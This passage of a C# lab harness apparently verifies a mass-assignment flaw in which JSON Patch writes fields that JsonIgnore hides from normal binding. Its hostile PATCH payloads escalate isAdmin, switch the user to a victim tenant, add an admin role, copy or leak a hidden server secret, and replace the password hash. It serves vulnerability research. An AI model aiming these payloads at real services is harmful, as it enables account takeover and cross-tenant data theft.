            kind + " baseline GET omits Always-hidden serverSecret/passwordHash");

        var baselineLogin = await LoginAsync(client, kind, "user-pass");
        Print("login baseline " + kind + " (user-pass)", baselineLogin.Status, baselineLogin.Body);
        Check(baselineLogin.Status == 200 && baselineLogin.Body.Contains("\"isAdmin\":false", StringComparison.OrdinalIgnoreCase),
            kind + " baseline login is non-admin");
        var baselineAdmin = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/admin/secret", token: baselineLogin.Token);
        Print("admin with baseline token (must be 403)", baselineAdmin.Status, baselineAdmin.Body);
        Check(baselineAdmin.Status == 403, kind + " baseline admin is 403");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before normal PUT whenreading control");
        await SendAndPrintAsync(client, HttpMethod.Put, route,
            "{\"name\":\"bob\",\"publicCopy\":\"put-copy\",\"isAdmin\":true,\"tenantId\":\"victim-tenant\",\"settings\":{\"featureFlag\":\"on\",\"adminEnabled\":true},\"roles\":[\"admin\"],\"serverSecret\":\"overwritten-by-put\",\"passwordHash\":\"overwritten-hash\"}",
            "application/json", null, "normal JSON PUT with the server-owned values (control: normal STJ input must ignore WhenReading and Always members)");
        var afterPutGet = await SendAsync(client, HttpMethod.Get, route);
        Print("GET after normal PUT (isAdmin must remain false; output-visible fields still shown)", afterPutGet.Status, afterPutGet.Body);
        Check(afterPutGet.Status == 200 && afterPutGet.Body.Contains("\"isAdmin\":false", StringComparison.OrdinalIgnoreCase),
            kind + " normal STJ PUT leaves WhenReading IsAdmin false");
        Check(!afterPutGet.Body.Contains("serverSecret", StringComparison.OrdinalIgnoreCase),
            kind + " normal STJ PUT leaves Always-hidden serverSecret absent");
        var afterPutLogin = await LoginAsync(client, kind, "user-pass");
        Print("login after normal PUT (must still succeed with user-pass and isAdmin=false)", afterPutLogin.Status, afterPutLogin.Body);
        Check(afterPutLogin.Status == 200 && afterPutLogin.Body.Contains("\"isAdmin\":false", StringComparison.OrdinalIgnoreCase),
            kind + " normal STJ PUT does not bind WhenReading IsAdmin");
        var afterPutAdmin = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/admin/secret", token: afterPutLogin.Token);
        Print("admin after normal PUT (must be 403)", afterPutAdmin.Status, afterPutAdmin.Body);
        Check(afterPutAdmin.Status == 403, kind + " normal STJ PUT leaves admin endpoint at 403");
        var afterPutFeature = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/feature");
        Print("feature after normal PUT (must be off/false)", afterPutFeature.Status, afterPutFeature.Body);
        Check(afterPutFeature.Body.Contains("\"feature\":\"off\"", StringComparison.OrdinalIgnoreCase) &&
              afterPutFeature.Body.Contains("\"adminEnabled\":false", StringComparison.OrdinalIgnoreCase),
            kind + " normal STJ PUT does not bind WhenReading Settings");
        var afterPutRole = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/role");
        Print("role after normal PUT (must be 403)", afterPutRole.Status, afterPutRole.Body);
        Check(afterPutRole.Status == 403, kind + " normal STJ PUT does not bind WhenReading Roles");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before hostile WhenReading IsAdmin write");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/isAdmin\",\"value\":true}]",
            "application/json-patch+json", null, "HOSTILE PATCH replace /isAdmin -> true (WhenReading server-owned field)");
        var adminLogin = await LoginAsync(client, kind, "user-pass");
        Print("login after hidden WhenReading IsAdmin write", adminLogin.Status, adminLogin.Body);
        Check(adminLogin.Status == 200 && adminLogin.Body.Contains("\"isAdmin\":true", StringComparison.OrdinalIgnoreCase),
            kind + " WhenReading IsAdmin write is re-minted in login claims");
        var adminAfterPatch = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/admin/secret", token: adminLogin.Token);
        Print("admin after hidden WhenReading IsAdmin write (must be 200)", adminAfterPatch.Status, adminAfterPatch.Body);
        Check(adminAfterPatch.Status == 200, kind + " WhenReading IsAdmin write reaches admin endpoint");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before WhenReading tenant write");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/tenantId\",\"value\":\"victim-tenant\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH replace /tenantId -> victim-tenant");
        var tenantLogin = await LoginAsync(client, kind, "user-pass");
        Print("login after WhenReading TenantId write", tenantLogin.Status, tenantLogin.Body);
        Check(tenantLogin.Status == 200 && tenantLogin.Body.Contains("\"tenant\":\"victim-tenant\"", StringComparison.OrdinalIgnoreCase),
            kind + " WhenReading TenantId write changes the tenant claim");
        var tenantData = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/tenant/data", token: tenantLogin.Token);
        Print("tenant data after WhenReading TenantId write", tenantData.Status, tenantData.Body);
        Check(tenantData.Status == 200 && tenantData.Body.Contains("victim-tenant-data-9001", StringComparison.Ordinal),
            kind + " WhenReading TenantId write reaches victim tenant data");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before WhenReading nested settings");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/settings/featureFlag\",\"value\":\"on\"},{\"op\":\"replace\",\"path\":\"/settings/adminEnabled\",\"value\":true}]",
            "application/json-patch+json", null, "HOSTILE PATCH nested WhenReading Settings traversal");
        var feature = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/feature");
        Print("feature after nested WhenReading Settings patch", feature.Status, feature.Body);
        Check(feature.Status == 200 && feature.Body.Contains("\"feature\":\"on\"", StringComparison.OrdinalIgnoreCase) &&
              feature.Body.Contains("\"adminEnabled\":true", StringComparison.OrdinalIgnoreCase),
            kind + " WhenReading Settings write is observed");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before WhenReading roles add");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"add\",\"path\":\"/roles/-\",\"value\":\"admin\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH add /roles/- admin (setter-less WhenReading list)");
        var role = await SendAsync(client, HttpMethod.Get, "/api/" + kind + "/role");
        Print("role after WhenReading Roles add (must be 200)", role.Status, role.Body);
        Check(role.Status == 200, kind + " WhenReading getter-only Roles list is writable");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before secret copy");
        var copyResult = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"copy\",\"from\":\"/serverSecret\",\"path\":\"/name\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH copy /serverSecret -> /name (Always-hidden)");
        Check(copyResult.Status == 200 && copyResult.Body.Contains("s3cr3t-server-only", StringComparison.Ordinal),
            kind + " Always-hidden serverSecret read via copy");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before test oracle");
        var testResult = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"test\",\"path\":\"/serverSecret\",\"value\":\"wrong-guess\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH test /serverSecret with wrong guess");
        Check(testResult.Status == 400 && testResult.Body.Contains("s3cr3t-server-only", StringComparison.Ordinal),
            kind + " Always-hidden serverSecret leaks in test error body");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before password hash write");
        var attackerHash = LabUtil.Sha256Hex("attacker-pass");
        await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/passwordHash\",\"value\":\"" + attackerHash + "\"}]",
            "application/json-patch+json", null, "HOSTILE PATCH replace /passwordHash with sha256(attacker-pass)");
        var oldLogin = await LoginAsync(client, kind, "user-pass");
        Print("login with original user-pass after Always-hidden PasswordHash write (must be 401)", oldLogin.Status, oldLogin.Body);
        Check(oldLogin.Status == 401, kind + " PasswordHash write invalidates the original password");
        var newLogin = await LoginAsync(client, kind, "attacker-pass");
        Print("login with attacker-pass after PasswordHash write (must be 200)", newLogin.Status, newLogin.Body);
        Check(newLogin.Status == 200, kind + " PasswordHash write accepts the chosen password");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before negative and benign controls");
        var negative = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/noSuchProperty\",\"value\":1}]",
            "application/json-patch+json", null, "negative control PATCH /noSuchProperty (must be 400)");
        Check(negative.Status == 400, kind + " negative /noSuchProperty is 400");
        var benign = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/name\",\"value\":\"carol\"}]",
            "application/json-patch+json", null, "benign control PATCH exposed /name (must be 200)");
        Check(benign.Status == 200, kind + " benign exposed /name is 200");

        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset before media-type control");
        var jsonMedia = await SendAndPrintAsync(client, HttpMethod.Patch, route,
            "[{\"op\":\"replace\",\"path\":\"/isAdmin\",\"value\":true}]",
            "application/json", null, "media-type control PATCH with application/json (hybrid: STJ regular formatter)");
        Check(jsonMedia.Status == 400, kind + " application/json PATCH in hybrid config is 400");
    }

    private static async Task TestControlKindAsync(HttpClient client, string kind)
    {
        var route = "/api/" + kind + "/users";
        Console.WriteLine();
        Console.WriteLine("## CONTROL KIND " + kind + " (attribute is NOT honored by this mode's normal contract)");
        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset control kind " + kind);
        var get = await SendAsync(client, HttpMethod.Get, route);
        Print("GET control " + kind + " (field is expected to be visible here)", get.Status, get.Body);
        Check(get.Status == 200 && get.Body.Contains("isAdmin", StringComparison.OrdinalIgnoreCase),
            kind + " control GET exposes isAdmin (not hidden in this mode)");
        await SendAndPrintAsync(client, HttpMethod.Put, route,
            "{\"name\":\"bob\",\"isAdmin\":true}",
            "application/json", null, "normal PUT isAdmin=true on the control kind (expected to bind)");
        var login = await LoginAsync(client, kind, "user-pass");
        Print("login after control normal PUT", login.Status, login.Body);
        Check(login.Status == 200 && login.Body.Contains("\"isAdmin\":true", StringComparison.OrdinalIgnoreCase),
            kind + " control normal PUT binds isAdmin because the normal contract does not honor the other serializer's attribute");
        await PostAsync(client, "/api/" + kind + "/reset", null, "application/json", null, "reset control kind " + kind + " after check");
    }

    private static async Task GetAndPrintAsync(HttpClient client, string path, string label)
    {
        var result = await SendAsync(client, HttpMethod.Get, path);
        Print(label, result.Status, result.Body);
    }

    private static async Task<(int Status, string Body)> SendAndPrintAsync(HttpClient client, HttpMethod method, string path, string? json, string mediaType, string? token, string label)
    {
        var result = await SendAsync(client, method, path, json, mediaType, token);
        Print(label, result.Status, result.Body);
        return result;
    }

    private static async Task PostAsync(HttpClient client, string path, string? json, string mediaType, string? token, string label)
    {
        var result = await SendAsync(client, HttpMethod.Post, path, json, mediaType, token);
        Print(label, result.Status, result.Body);
    }

    private static async Task<(int Status, string Body)> SendAsync(HttpClient client, HttpMethod method, string path, string? json = null, string mediaType = "application/json", string? token = null)
    {
        using var request = new HttpRequestMessage(method, path);
        if (json is not null)
        {
            request.Content = new StringContent(json, Encoding.UTF8, mediaType);
        }

        if (token is not null)
        {
            request.Headers.Authorization = new AuthenticationHeaderValue("Bearer", token);
        }

        using var response = await client.SendAsync(request);
        var body = await response.Content.ReadAsStringAsync();
        return ((int)response.StatusCode, body);
    }

    private static async Task<(int Status, string Body, string? Token)> LoginAsync(HttpClient client, string kind, string password)
    {
        var result = await SendAsync(client, HttpMethod.Post, "/api/" + kind + "/login",
            "{\"username\":\"alice\",\"password\":\"" + password + "\"}", "application/json");
        string? token = null;
        try
        {
            using var doc = JsonDocument.Parse(result.Body);
            if (doc.RootElement.TryGetProperty("token", out var tokenElement))
            {
                token = tokenElement.GetString();
            }
        }
        catch
        {
            // invalid JSON or non-200 login; token stays null
        }

        return (result.Status, result.Body, token);
    }

    private static void Print(string label, int status, string body)
    {
        Console.WriteLine();
        Console.WriteLine("### " + label);
        Console.WriteLine(body);
        Console.WriteLine("HTTP " + status);
    }

    private static void Check(bool condition, string label)
    {
        Console.WriteLine((condition ? "PASS | " : "FAIL | ") + label);
        if (!condition)
        {
            Failures.Add(label);
        }
    }
}

public static class LabUtil
{
    public static object Describe(Assembly assembly)
    {
        var location = assembly.Location;
        var sha256 = "";
        try
        {
            sha256 = Convert.ToHexString(SHA256.HashData(File.ReadAllBytes(location))).ToLowerInvariant();
        }
        catch
        {
            // Dynamic or single-file assembly has no file location.
        }

        return new
        {
            name = assembly.GetName().Name,
            version = assembly.GetName().Version?.ToString(),
            informational = assembly.GetCustomAttribute<AssemblyInformationalVersionAttribute>()?.InformationalVersion,
            location,
            sha256,
        };
    }

    public static string Sha256Hex(string value)
    {
        return Convert.ToHexString(SHA256.HashData(Encoding.UTF8.GetBytes(value))).ToLowerInvariant();
    }

    public static string Base64Url(byte[] bytes)
    {
        return Convert.ToBase64String(bytes).Replace('+', '-').Replace('/', '_').TrimEnd('=');
    }

    public static byte[] FromBase64Url(string text)
    {
        var padded = text.Replace('-', '+').Replace('_', '/');
        switch (padded.Length % 4)
        {
            case 2:
                padded += "==";
                break;
            case 3:
                padded += "=";
                break;
        }

        return Convert.FromBase64String(padded);
    }
}
